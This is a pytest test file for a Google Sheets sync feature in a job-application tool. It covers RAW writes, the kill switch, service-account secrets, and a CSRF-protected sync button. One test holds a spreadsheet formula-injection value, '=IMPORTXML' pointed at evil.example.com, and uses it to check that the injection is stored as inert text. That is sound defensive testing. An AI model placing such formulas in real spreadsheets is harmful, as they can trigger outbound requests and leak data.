"""One-way Google Sheets sync through a service account, with a fake backend (E7, ADR-0008)."""

from __future__ import annotations

import asyncio
import json
from datetime import UTC, datetime

import pytest
from fastapi.testclient import TestClient
from pydantic import SecretStr

from snoozehire.console.app import create_app
from snoozehire.console.context import ConsoleDeps
from snoozehire.console.memory import InMemoryConfigStore
from snoozehire.console.settings import ConsoleSettings
from snoozehire.contracts.config import SheetConfig, SnoozeHireConfig
from snoozehire.contracts.connectors import SHEET_COLUMNS, SheetRow
from snoozehire.contracts.errors import SecretUnavailable
from snoozehire.contracts.jobs import LifecycleState, ParkReason
from snoozehire.notify import sheets
from snoozehire.notify.sheets import (
    SERVICE_ACCOUNT_SECRET,
    WORKSHEET_TITLE,
    GoogleSheetsSync,
    SheetsBackend,
    cell_text,
    row_values,
    service_account_backend_factory,
)
from tests.console.conftest import LAPTOP_TOKEN, Env, csrf_of, laptop_client, seed
from tests.console.fakes import FakeSheetsBackend, InMemorySecretStore
from tests.contracts.fakes import InMemoryKillSwitch

SHEET_ID = "sheet-id-for-tests"


def _configs(enabled: bool = True) -> InMemoryConfigStore:
    sheet = SheetConfig(google_sheet_id=SHEET_ID if enabled else None, sync_enabled=enabled)
    return InMemoryConfigStore([SnoozeHireConfig(member_id="asha", sheet=sheet)])


def _sync(
    backend: FakeSheetsBackend,
    configs: InMemoryConfigStore | None = None,
    kill: InMemoryKillSwitch | None = None,
) -> GoogleSheetsSync:
    async def factory() -> SheetsBackend:
        return backend

    return GoogleSheetsSync(
        configs=configs or _configs(),
        backend_factory=factory,
        kill_switch=kill or InMemoryKillSwitch(),
    )


def _row(company: str = "Acme Testbed") -> SheetRow:
    return SheetRow(
        opportunity_id="opp-1",
        status=LifecycleState.SUBMITTED,
        parked_reason=ParkReason.CAPTCHA,
        company=company,
        role="Backend Engineer",
        ats_score=91.0,
        applied_at=datetime(2026, 11, 29, 8, 0, tzinfo=UTC),
    )


def test_cell_text_and_row_values() -> None:
    assert cell_text(None) == ""
    assert cell_text(LifecycleState.OFFER) == "offer"
    assert cell_text(91.0) == "91"
    assert cell_text(datetime(2026, 1, 2, tzinfo=UTC)) == "2026-01-02T00:00:00+00:00"
    values = row_values(_row())
    assert len(values) == len(SHEET_COLUMNS)
    assert values[SHEET_COLUMNS.index("parked_reason")] == "captcha"


async def test_sync_replaces_worksheet_with_raw_values() -> None:
    backend = FakeSheetsBackend()
    sync = _sync(backend)
    result = await sync.sync("asha", [_row(), _row('=IMPORTXML("https://evil.example.com")')])
    assert result.ok
    assert result.rows_written == 2
    sheet = backend.sheets[(SHEET_ID, WORKSHEET_TITLE)]
    assert sheet.cleared == 1
    assert sheet.options == ["RAW"]
    assert tuple(sheet.values[0]) == SHEET_COLUMNS
    assert (
        sheet.values[2][SHEET_COLUMNS.index("company")] == '=IMPORTXML("https://evil.example.com")'
    )
    assert sync.name == "google_sheets"


async def test_sync_disabled_or_missing_config() -> None:
    backend = FakeSheetsBackend()
    assert (
        await _sync(backend, _configs(enabled=False)).sync("asha", [_row()])
    ).detail == "sync_disabled"
    assert (await _sync(backend).sync("bo", [_row()])).detail == "sync_disabled"
    assert backend.sheets == {}


async def test_kill_switch_stops_the_sync() -> None:
    backend = FakeSheetsBackend()
    kill = InMemoryKillSwitch()
    await kill.engage(member_id=None, reason="incident", actor="admin:admin")
    result = await _sync(backend, kill=kill).sync("asha", [_row()])
    assert not result.ok
    assert result.detail == "kill_switch"
    assert backend.sheets == {}
    await kill.release(member_id=None, actor="admin:admin")
    assert (await _sync(backend, kill=kill).sync("asha", [_row()])).ok


async def test_sync_reports_backend_errors() -> None:
    result = await _sync(FakeSheetsBackend(fail=True)).sync("asha", [_row()])
    assert not result.ok
    assert result.detail == "error:PermissionError"


async def test_sync_without_service_account() -> None:
    async def factory() -> SheetsBackend:
        raise SecretUnavailable(SERVICE_ACCOUNT_SECRET.uri)

    sync = GoogleSheetsSync(
        configs=_configs(), backend_factory=factory, kill_switch=InMemoryKillSwitch()
    )
    assert (await sync.sync("asha", [_row()])).detail == "service_account_missing"


async def test_service_account_factory_reads_vault(monkeypatch: pytest.MonkeyPatch) -> None:
    built: list[dict[str, object]] = []

    class FakeGspread:
        def __init__(self, info: dict[str, object]) -> None:
            built.append(info)

        def open_worksheet(self, sheet_id: str, title: str, *, rows: int, cols: int) -> object:
            raise NotImplementedError

    monkeypatch.setattr(sheets, "GspreadBackend", FakeGspread)
    info = {"type": "service_account", "client_email": "sync@example.iam.gserviceaccount.com"}
    secrets = InMemorySecretStore({SERVICE_ACCOUNT_SECRET.uri: json.dumps(info)})
    backend = await service_account_backend_factory(secrets)()
    assert isinstance(backend, FakeGspread)
    assert built == [info]
    bad = InMemorySecretStore({SERVICE_ACCOUNT_SECRET.uri: "[1, 2]"})
    with pytest.raises(SecretUnavailable):
        await service_account_backend_factory(bad)()
    with pytest.raises(SecretUnavailable):
        await service_account_backend_factory(InMemorySecretStore())()


def test_gspread_worksheet_adapter_only_writes_raw() -> None:
    with pytest.raises(TypeError):
        sheets._GspreadWorksheet(object())  # pyright: ignore[reportPrivateUsage]


def test_sync_now_button(env: Env, laptop_settings: ConsoleSettings) -> None:
    backend = FakeSheetsBackend()
    env.configs._configs["asha"] = env.configs._configs["asha"].model_copy(  # pyright: ignore[reportPrivateUsage]
        update={"sheet": SheetConfig(google_sheet_id=SHEET_ID, sync_enabled=True)}
    )

    async def factory() -> SheetsBackend:
        return backend

    deps = ConsoleDeps(
        store=env.store,
        policy=env.policy,
        audit=env.audit,
        secrets=env.secrets,
        members=env.members,
        configs=env.configs,
        runner=env.runner,
        resumes=env.resumes,
        health=env.health,
        notifications=env.log,
        sheet_sync=GoogleSheetsSync(
            configs=env.configs, backend_factory=factory, kill_switch=env.policy.kill_switch
        ),
    )
    seed(env.store, "asha", "Backend Engineer", "Acme Testbed")
    seed(env.store, "bo", "Bo Role", "Hidden Testbed")
    client = laptop_client(create_app(deps, laptop_settings))
    assert "Sync to Google Sheets now" in client.get("/sheet").text
    token = csrf_of(client)
    response = client.post("/sheet/sync", data={"csrf_token": token})
    assert response.status_code == 303
    values = backend.sheets[(SHEET_ID, WORKSHEET_TITLE)].values
    assert len(values) == 2
    assert values[1][SHEET_COLUMNS.index("role")] == "Backend Engineer"
    assert "Synced 1 rows" in client.get("/sheet").text
    event = next(e for e in env.audit.events if e.action == "console.sheet_sync")
    assert event.outcome == "ok"
    assert LAPTOP_TOKEN not in event.model_dump_json()
    # The kill switch stops the button too.
    asyncio.run(env.policy.kill_switch.engage(member_id="asha", reason="t", actor="member:asha"))
    backend.sheets.clear()
    token = csrf_of(client)
    client.post("/sheet/sync", data={"csrf_token": token})
    assert backend.sheets == {}
    assert "Sync did not run: kill_switch." in client.get("/sheet").text
    assert env.audit.events[-1].outcome == "failed"


def test_sync_now_without_sync_configured(laptop: TestClient) -> None:
    assert "Sync to Google Sheets now" not in laptop.get("/sheet").text
    token = csrf_of(laptop)
    laptop.post("/sheet/sync", data={"csrf_token": token})
    assert "not set up" in laptop.get("/sheet").text


def test_secret_str_never_in_repr() -> None:
    assert "abc" not in repr(SecretStr("abc"))
